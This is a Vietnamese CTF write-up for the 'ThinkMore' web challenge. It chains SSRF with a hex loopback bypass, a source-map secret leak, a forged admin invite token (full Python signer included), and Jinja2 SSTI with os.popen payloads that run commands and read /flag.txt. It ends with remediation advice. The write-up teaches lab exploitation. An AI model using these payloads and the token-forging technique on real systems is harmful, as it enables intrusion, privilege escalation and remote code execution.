# ThinkMore - CTF Web Writeup

**Category:** Web  
**Challenge:** ThinkMore  
**Điểm:** 484  
**Mục tiêu:** phân tích luồng hoạt động của Vendor Review Portal, nối nhiều lỗi nhỏ thành chuỗi khai thác hoàn chỉnh.  
**Flag:** `LYKNCTF{372034f94bac4a11b84aa180e9da8f88}`

> Bài viết này chỉ mô tả lại quá trình giải trong môi trường CTF được cấp quyền. Không áp dụng các kỹ thuật này lên hệ thống thật khi chưa được phép.

![Challenge info](assets/images/screenshot_01_7d4a98ae.png)

## 1. Tóm tắt hướng giải

Luồng khai thác cuối cùng:

```text
Recon giao diện + JS
  ↓
Xác nhận app có template rendering qua /profile
  ↓
Tìm /mirror nhận logo_url và server fetch URL
  ↓
SSRF tới renderer nội bộ qua bypass loopback bằng 0x7f000001
  ↓
Đọc debug info + source map nội bộ
  ↓
Source map lộ /invite/accept và thuật toán tạo invite token
  ↓
Forge token admin/backoffice
  ↓
Truy cập /admin
  ↓
Sửa Billing Template và render bằng Jinja2 worker
  ↓
Jinja2 SSTI → đọc /flag.txt
```

Điểm hay của bài là không có một payload “thần kỳ” từ đầu. Mình phải đọc từng tín hiệu nhỏ trong ứng dụng rồi nối chúng lại.

---

## 2. Recon ban đầu

Ứng dụng là **Vendor Review Portal**, có các trang login/register, dashboard, profile và chức năng mirror vendor logo.

![Login page](assets/images/screenshot_02_74c388cc.png)

Sau khi đăng ký và đăng nhập, dashboard cho biết user hiện tại có role `user`. Phần quan trọng nằm ở dòng mô tả vendor queue:

```text
Cached previews are stored as text responses for review.
Remote warm-up jobs are delegated to a separate renderer worker.
```

Câu này cho thấy app có một worker nội bộ làm nhiệm vụ fetch/render nội dung preview.

![Dashboard user](assets/images/screenshot_04_6826d2eb.png)

Header HTTP cũng lộ thông tin release:

```http
X-Release: review-2026.04-teamA
Set-Cookie: PHPSESSID=...
```

`X-Release` về sau được dùng trong công thức ký invite token.

![HTTP headers](assets/images/screenshot_07_05757073.png)

---

## 3. Đọc JavaScript: filter phía client không phải bảo mật thật

Trong `/assets/app.js`, có đoạn chặn các cú pháp template như:

```js
if (value.includes('{{') || value.includes('{%') || value.includes('{#') || value.includes('%}')) {
    event.preventDefault();
    warning.hidden = false;
    warning.textContent = 'The browser editor blocked protected placeholder syntax.';
}
```

![app.js client side filter](assets/images/screenshot_03_6f4ddea6.png)

Điều này là hint rất lớn: app có nơi render template. Nhưng filter này chỉ chạy ở browser, nên request gửi bằng Burp hoặc curl vẫn bypass được.

Bài học: **validation phía client chỉ hỗ trợ UX, không thể xem là cơ chế bảo mật.**

---

## 4. Enum route đúng cách

Ban đầu scan vào `/login` không hiệu quả vì nó chỉ fuzz dưới nhánh `/login/...`.

![Dirsearch sai hướng](assets/images/screenshot_05_4967632e.png)

Sau khi đăng nhập và dùng cookie hợp lệ, enum từ gốc `/` tìm được các route quan trọng:

```text
/profile
/mirror
/admin
/dashboard
/router.php
```

![ffuf authenticated](assets/images/screenshot_08_4282de63.png)

`/router.php` trả body rỗng nhưng tồn tại, gợi ý app dùng front-controller/router kiểu PHP.

![router.php](assets/images/screenshot_06_c96202a7.png)

---

## 5. Xác nhận SSTI surface ở profile

Form `/profile` cho phép đổi username. Dùng payload nhẹ:

```text
{{7*7}}
```

Gửi bằng curl/Burp rồi quay lại dashboard:

```html
<h1>Hello, 49</h1>
```

![Hello 49](assets/images/screenshot_14_6fe445b3.png)

Kết quả này xác nhận server đang render username qua một template expression. Tuy nhiên surface này chỉ là bước nhận diện engine/ý tưởng, chưa đủ để ra flag.

---

## 6. Phân tích /mirror: entry point SSRF

Trang `/mirror` có form:

```text
name
logo_url
```

![Mirror form](assets/images/screenshot_10_b3e36f06.png)

Khi gửi URL hợp lệ, server fetch URL đó rồi lưu kết quả vào cached preview. Điều này đúng với mô tả trên dashboard về “Remote warm-up jobs”.

![Cached preview](assets/images/screenshot_15_3689d1aa.png)

Ban đầu thử các URL loopback phổ biến như `127.0.0.1`, `localhost`, `127.1` bị reject. Nhưng filter này không chuẩn hóa toàn bộ biểu diễn IP. Dùng dạng hex của loopback:

```text
http://0x7f000001:5000/
```

thì chạm được renderer nội bộ.

---

## 7. Internal renderer debug leak

Khi SSRF tới renderer nội bộ port 5000, response lộ các biến debug:

```text
TEAM_SLUG=vrp-alpha
INVITE_KEY_PART=renderer-preview-seed
BUILD_LABEL=invoice-renderer-debug
INSTANCE_SEED=<instance_seed>
DEBUG_ASSET=/static/internal-app.js.map
```

Đây là pivot quan trọng. Nó cho biết có file source map nội bộ:

```text
/static/internal-app.js.map
```

---

## 8. Source map lộ route ẩn và công thức tạo token

Fetch tiếp source map qua SSRF:

```text
http://0x7f000001:5000/static/internal-app.js.map
```

Trong source map có logic:

```js
const hiddenRoute = '/invite/accept';
const requiredScope = 'backoffice';
const requiredRole = 'admin';

function deriveSecret(inviteKeyPart, teamSlug, release, instanceSeed) {
  return sha256(`${inviteKeyPart}:${teamSlug}:${release}:${instanceSeed}`);
}
```

Source map cũng mô tả payload token cần có:

```json
{
  "email": "test@gmail.com",
  "exp": 1783436246,
  "role": "admin",
  "scope": "backoffice",
  "team": "vrp-alpha"
}
```

Tức là muốn vào admin, cần tạo invite token hợp lệ cho email hiện tại.

---

## 9. Forge invite token admin

Các thành phần đã có:

```text
email           = test@gmail.com
teamSlug        = vrp-alpha
inviteKeyPart   = renderer-preview-seed
release         = review-2026.04-teamA
instanceSeed    = lấy từ debug endpoint
role            = admin
scope           = backoffice
```

Điểm mình bị vấp một lần: HMAC key phải là **raw digest** của SHA-256, không phải chuỗi hex digest.

Python tạo token:

```python
import json, base64, hashlib, hmac, time

email = "test@gmail.com"
team_slug = "vrp-alpha"
invite_key_part = "renderer-preview-seed"
release = "review-2026.04-teamA"
instance_seed = "<INSTANCE_SEED_TU_DEBUG>"

payload = {
    "email": email,
    "exp": int(time.time()) + 3600,
    "role": "admin",
    "scope": "backoffice",
    "team": team_slug,
}

canonical = json.dumps(
    {k: payload[k] for k in sorted(payload)},
    separators=(",", ":"),
)
encoded = base64.urlsafe_b64encode(canonical.encode()).decode().rstrip("=")

secret_raw = hashlib.sha256(
    f"{invite_key_part}:{team_slug}:{release}:{instance_seed}".encode()
).digest()

sig = hmac.new(secret_raw, canonical.encode(), hashlib.sha256).hexdigest()
print(encoded + "." + sig)
```

Gửi token:

```bash
curl -i -s -b jar.txt -c jar.txt -X POST "$BASE/invite/accept" \
  --data-urlencode "token=$TOKEN"
```

Nếu đúng, server redirect:

```http
Location: /admin
```

Sau đó vào được trang admin.

---

## 10. Admin Billing Template

Trang `/admin` có chức năng sửa billing template và generate preview:

```text
/admin/billing/template
/admin/billing/preview
```

![Admin Billing](assets/images/screenshot_29_d9585e19.png)

Trang ghi rõ:

```text
Template changes are stored by the PHP frontend and rendered by the internal invoice worker during preview.
Available context fields: customer_name, reviewer_name, amount.
```

Test payload:

```text
CN={{customer_name}} RN={{reviewer_name}} AM={{amount}} M={{7*7}}
```

Kết quả:

```text
CN=Cedar Supplies RN=test AM=1480 M=49
```

Vậy admin billing preview là SSTI thật, được render bởi worker nội bộ.

---

## 11. Xác định engine là Jinja2

Các test sau hoạt động:

```text
{{"abc"}}          → abc
{{customer_name|upper}} → CEDAR SUPPLIES
{{[1,2,3]|length}} → 3
{{cycler}}         → <class 'jinja2.utils.Cycler'>
{{namespace}}      → <class 'jinja2.utils.Namespace'>
```

`cycler` và `namespace` là dấu hiệu rất rõ của **Jinja2**.

![Jinja2 tests](assets/images/screenshot_20_4a8449ed.png)

---

## 12. Đọc flag qua Jinja2 SSTI trong worker

Kiểm tra quyền thực thi trong môi trường CTF:

```jinja2
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

Kết quả:

```text
uid=0(root) gid=0(root) groups=0(root)
```

Sau đó tìm vị trí flag:

```jinja2
{{cycler.__init__.__globals__.os.popen('find / -name *flag* 2>/dev/null').read()}}
```

Tìm được:

```text
/flag.txt
```

Payload cuối:

```jinja2
{{cycler.__init__.__globals__.os.popen('cat /flag.txt').read()}}
```

Kết quả:

```text
LYKNCTF{372034f94bac4a11b84aa180e9da8f88}
```

---

## 13. Chuỗi lỗi bảo mật trong bài

Bài này không chỉ có một lỗi. Nó là một chain:

```text
1. Client-side filter có thể bypass.
2. /profile render input bằng template.
3. /mirror cho server fetch URL do user nhập.
4. SSRF filter block loopback không đầy đủ.
5. Renderer nội bộ bật debug endpoint.
6. Source map nội bộ lộ route và thuật toán token.
7. Invite token tự forge được khi biết secret.
8. Admin billing template render bằng Jinja2 không sandbox.
9. Worker có quyền cao và đọc được /flag.txt.
```

Điểm mình thích nhất ở bài này là nó dạy tư duy:

```text
Đừng chỉ hỏi “payload là gì?”
Hãy hỏi “input này đi tới service nào, được xử lý bởi ai, và output nằm ở đâu?”
```

---

## 14. Cách vá nếu đây là hệ thống thật

Một số hướng phòng thủ:

- Không render trực tiếp input người dùng như template.
- Nếu bắt buộc dùng template động, dùng sandbox nghiêm ngặt và allowlist biến/hàm.
- Không deploy source map/debug endpoint ở production.
- Invite token phải dùng secret server-side không lộ qua client/debug.
- Không tin role/scope nếu token có thể tự ký hoặc lộ công thức ký.
- Với SSRF, cần normalize URL/IP trước khi allow/block.
- Chặn toàn bộ private network, loopback, link-local, metadata IP.
- Renderer worker nên chạy quyền thấp, không mount flag/secret nếu không cần.
- Tách network giữa frontend và internal service bằng policy rõ ràng.

---

## 15. Ghi chú portfolio intern pentest

Khi đưa bài này vào blog xin intern pentest, mình nên nhấn mạnh các kỹ năng thể hiện được:

```text
- Recon từ UI, HTTP header, JS và route behavior.
- Đọc hint kỹ thay vì brute force mù.
- Phân tích client-side validation và server-side behavior.
- Tìm và khai thác SSRF trong môi trường CTF.
- Hiểu cách source map/debug leak làm lộ logic bảo mật.
- Tự dựng payload ký token theo logic reverse được.
- Xác định template engine và khai thác SSTI trong lab.
- Biết rút ra khuyến nghị phòng thủ sau khai thác.
```

Một câu mô tả ngắn có thể dùng trong CV/blog:

> Solved a multi-stage web CTF challenge by chaining authenticated recon, SSRF to an internal renderer, source-map secret leakage, forged invite-token privilege escalation, and Jinja2 SSTI in an invoice preview worker to retrieve the flag.

---

## 16. Phụ lục ảnh

Toàn bộ ảnh gốc và ảnh bằng chứng nằm trong thư mục:

```text
assets/images/
```

Xem danh sách đầy đủ tại:

```text
IMAGES_GALLERY.md
```

![Contact sheet](assets/images/screenshot_index_contact_sheet.png)
